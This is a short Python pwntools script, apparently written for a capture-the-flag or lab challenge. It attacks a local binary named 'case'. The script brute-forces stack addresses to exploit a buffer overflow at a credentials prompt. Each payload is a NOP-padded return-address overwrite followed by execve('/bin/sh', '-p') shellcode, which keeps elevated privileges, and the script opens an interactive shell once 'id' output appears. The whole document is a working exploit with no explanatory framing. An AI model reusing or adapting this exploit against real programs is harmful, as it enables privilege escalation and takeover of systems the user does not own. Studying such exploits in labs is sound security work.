from pwn import *

context.arch = "amd64"
context.log_level = "error"

OFFSET = 88
shellcode = asm( shellcraft.execve( '/bin/sh', ['/bin/sh', '-p'], 0 ))

base = 0x7fffffffe1d0      #gdb: p/x $rbp-0x50

for addr in range( base - 0x500, base + 0x500, 16 ):
    payload  = b"\x90" * OFFSET
    payload += p64( addr )
    payload += shellcode

    p = process( "./case" )
    try:
        p.sendlineafter( b"Enter credentials: ", payload )
        p.sendline( b"id" )
        out = p.recvrepeat( 0.2 )
        if b"uid=" in out:
            p.interactive()
            break
    except EOFError:
        pass
    p.close()